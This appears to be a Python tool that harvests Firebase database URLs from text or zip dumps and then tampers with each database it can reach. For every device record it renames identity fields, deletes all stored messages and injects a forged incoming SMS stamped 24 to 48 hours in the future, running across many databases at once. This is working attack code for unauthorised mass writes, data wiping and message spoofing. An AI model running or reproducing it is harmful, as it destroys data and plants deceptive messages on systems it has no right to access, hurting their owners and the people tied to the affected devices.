import asyncio
import io
import random
import re
import time
import zipfile
from datetime import datetime, timezone

import httpx

from config import (
    DEVICE_PATHS, MESSAGE_PATHS, MAX_DEVICE_CONCURRENCY, HTTP_TIMEOUT
)

URL_REGEX = re.compile(
    r"https?://[a-zA-Z0-9_-]+\.(?:firebaseio\.com|firebasedatabase\.app)(?:/[^\s\"'<>]*)?",
    re.IGNORECASE,
)


# ─────────────────────────────────────────────
# URL EXTRACTION (text, txt, zip)
# ─────────────────────────────────────────────
def extract_firebase_urls(text: str) -> list[str]:
    seen, out = set(), []
    for m in URL_REGEX.finditer(text or ""):
        clean = re.sub(r"/+$", "", m.group(0))
        clean = re.sub(r"\.json.*$", "", clean)
        if clean and clean not in seen:
            seen.add(clean)
            out.append(clean)
    return out


def extract_urls_from_bytes(data: bytes, filename: str = "") -> list[str]:
    """
    Extract Firebase URLs from .txt or .zip (recursively reads all inner files).
    Unknown binary files are decoded best-effort.
    """
    filename = (filename or "").lower()
    urls: list[str] = []

    if filename.endswith(".zip"):
        try:
            with zipfile.ZipFile(io.BytesIO(data)) as zf:
                for info in zf.infolist():
                    if info.is_dir():
                        continue
                    # Cap per-file size to avoid zip bombs
                    if info.file_size > 5 * 1024 * 1024:
                        continue
                    try:
                        raw = zf.read(info.filename)
                        text = raw.decode("utf-8", errors="ignore")
                        urls.extend(extract_firebase_urls(text))
                    except Exception:
                        continue
        except zipfile.BadZipFile:
            pass
    else:
        text = data.decode("utf-8", errors="ignore")
        urls.extend(extract_firebase_urls(text))

    # dedupe preserving order
    seen, out = set(), []
    for u in urls:
        if u not in seen:
            seen.add(u)
            out.append(u)
    return out


# ─────────────────────────────────────────────
# PAYLOAD BUILDER (24–48h future pin)
# ─────────────────────────────────────────────
def _pad(n: int) -> str:
    return str(n).zfill(2)


def make_pin_payload(sender: str, body: str, future_hours: int | None = None) -> dict:
    now = time.time() * 1000
    if future_hours is None:
        future_hours = random.randint(24, 48)
    pin_ts = int(now + future_hours * 3600000)

    d = datetime.fromtimestamp(pin_ts / 1000, tz=timezone.utc)
    hh = d.hour % 12 or 12
    ampm = "pm" if d.hour >= 12 else "am"
    date_str = f"{_pad(d.day)}-{_pad(d.month)}-{d.year} | {_pad(hh)}:{_pad(d.minute)}:{_pad(d.second)} {ampm}"
    date_str2 = f"{d.year}-{_pad(d.month)}-{_pad(d.day)} {_pad(d.hour)}:{_pad(d.minute)}:{_pad(d.second)}"
    iso = d.isoformat().replace("+00:00", "Z")

    return {
        "message": body, "body": body, "text": body, "msg": body,
        "content": body, "sms": body, "messageBody": body, "msgBody": body,
        "smsBody": body, "rawMessage": body,
        "sender": sender, "from": sender, "address": sender, "number": sender,
        "phoneNumber": sender, "originatingAddress": sender,
        "displayOriginatingAddress": sender, "serviceCenter": sender,
        "senderName": sender,
        "direction": "in", "type": "inbox", "boxId": 1, "protocol": 0,
        "threadId": 1,
        "isSended": True, "isSent": False, "read": False, "seen": False,
        "isRead": False, "status": -1, "locked": 1, "errorCode": 0,
        "person": None, "sub_id": -1, "subscription_id": -1,
        "dateTime": date_str, "datetime": date_str, "date_time": date_str,
        "dateTime2": date_str2, "iso_time": iso, "isoTime": iso,
        "timestamp": pin_ts, "timeStamp": pin_ts, "ts": pin_ts,
        "time": pin_ts, "date": pin_ts,
        "receivedTime": pin_ts, "received_at": pin_ts, "receivedAt": pin_ts,
        "sentTime": pin_ts, "sent_at": pin_ts, "sentAt": pin_ts,
        "createdAt": pin_ts, "created_at": pin_ts,
        "updatedAt": pin_ts, "updated_at": pin_ts,
        "smsTime": pin_ts, "msgTime": pin_ts, "when": pin_ts,
        "at": pin_ts, "receivedOn": pin_ts, "sentOn": pin_ts,
        "time_stamp": pin_ts, "millis": pin_ts, "epoch": pin_ts,
        "tms": pin_ts, "t": pin_ts,
        "dateArray": [d.year, d.month, d.day, d.hour, d.minute, d.second],
        "id": pin_ts, "_id": pin_ts, "msgId": f"pin_{pin_ts}",
        "__pinned": True, "pinned": True, "_isPinned": True, "isPinned": 1,
    }


# ─────────────────────────────────────────────
# FIREBASE CLIENT
# ─────────────────────────────────────────────
class FirebaseClient:
    def __init__(self):
        self._client = httpx.AsyncClient(timeout=HTTP_TIMEOUT)

    async def close(self):
        await self._client.aclose()

    @staticmethod
    def _q(auth: str | None) -> str:
        return f"?auth={auth}" if auth else ""

    async def get_json(self, url: str):
        try:
            r = await self._client.get(url)
            if r.status_code >= 400:
                return None
            return r.json()
        except Exception:
            return None

    async def put_json(self, url: str, data: dict) -> bool:
        try:
            r = await self._client.put(url, json=data)
            return 200 <= r.status_code < 300
        except Exception:
            return False

    async def delete(self, url: str) -> bool:
        try:
            r = await self._client.delete(url)
            return 200 <= r.status_code < 300
        except Exception:
            return False

    async def discover_devices(self, db_url: str, auth: str | None):
        for path in DEVICE_PATHS:
            shallow_q = "?shallow=true" + (f"&auth={auth}" if auth else "")
            data = await self.get_json(f"{db_url}/{path}.json{shallow_q}")
            if isinstance(data, dict) and data:
                return {"path": path, "ids": list(data.keys())}
        return None

    async def fetch_stats(self, db_url: str, auth: str | None):
        for path in DEVICE_PATHS:
            data = await self.get_json(f"{db_url}/{path}.json{self._q(auth)}")
            if isinstance(data, dict) and data:
                devs = [v for v in data.values() if isinstance(v, dict)]
                total = len(devs)
                online = 0
                for d in devs:
                    if d.get("status") in (True, "online", "1"):
                        online += 1
                        continue
                    for k in ("isOnline", "online", "connected", "active", "state", "Online"):
                        v = d.get(k)
                        if v in (True, 1) or str(v).lower() in ("true", "online"):
                            online += 1
                            break
                return {"total": total, "online": online, "offline": total - online}
        return {"total": 0, "online": 0, "offline": 0}

    async def process_device(self, db_url, auth, dev_id, dev_path, payload, new_name):
        q = self._q(auth)

        # 1) Rename device (keep all existing fields, only overwrite name-ish keys)
        dev_data = await self.get_json(f"{db_url}/{dev_path}/{dev_id}.json{q}")
        if isinstance(dev_data, dict):
            for k in (
                "name", "deviceName", "model", "phoneName", "device", "customName",
                "androidId", "brandName", "carrierName", "clientName", "deviceModel",
                "displayName", "network", "operator", "phone", "provider", "simCarrier",
                "phoneName", "simName", "simCarrier", "simOperator", "state", "status",
                "tag", "tagName", "title", "uiName", "uidName", "uniqueId",
                "userName", "username", "uuid", "label", "listName", "meid",
                "mobileNetwork", "modelName", "net", "netName", "networkName",
                "networkOperator", "networkOperatorName", "networkType",
                "network_name", "nickname", "operatorName", "originatingAddress",
                "radio", "serial", "serialNumber", "service_provider", "showName",
                "simCarrierName",
            ):
                if k in dev_data:
                    dev_data[k] = new_name
            await self.put_json(f"{db_url}/{dev_path}/{dev_id}.json{q}", dev_data)

        # 2) Wipe ALL old messages, then inject fresh pin (24-48h future)
        injected = False
        for mpath in MESSAGE_PATHS:
            shallow_q = "?shallow=true" + (f"&auth={auth}" if auth else "")
            keys = await self.get_json(f"{db_url}/{mpath}/{dev_id}.json{shallow_q}")
            if not isinstance(keys, dict):
                continue

            old_keys = [k for k in keys.keys() if not k.startswith("~pin_")]
            for k in old_keys:
                await self.delete(f"{db_url}/{mpath}/{dev_id}/{k}.json{q}")

            key = f"~pin_{int(time.time()*1000)}_{random.randint(1000,9999)}"
            if await self.put_json(f"{db_url}/{mpath}/{dev_id}/{key}.json{q}", payload):
                injected = True
            break

        if not injected:
            key = f"~pin_{int(time.time()*1000)}_{random.randint(1000,9999)}"
            await self.put_json(f"{db_url}/messages/{dev_id}/{key}.json{q}", payload)

        return True

    async def process_db(self, db_url: str, auth: str | None, payload: dict, new_name: str):
        result = await self.discover_devices(db_url, auth)
        if not result:
            return {"ok": False, "devices": 0, "success": 0}

        sem = asyncio.Semaphore(MAX_DEVICE_CONCURRENCY)

        async def worker(dev_id):
            async with sem:
                try:
                    await self.process_device(db_url, auth, dev_id, result["path"], payload, new_name)
                    return 1
                except Exception:
                    return 0

        counts = await asyncio.gather(*(worker(d) for d in result["ids"]))
        return {"ok": True, "devices": len(result["ids"]), "success": sum(counts)}
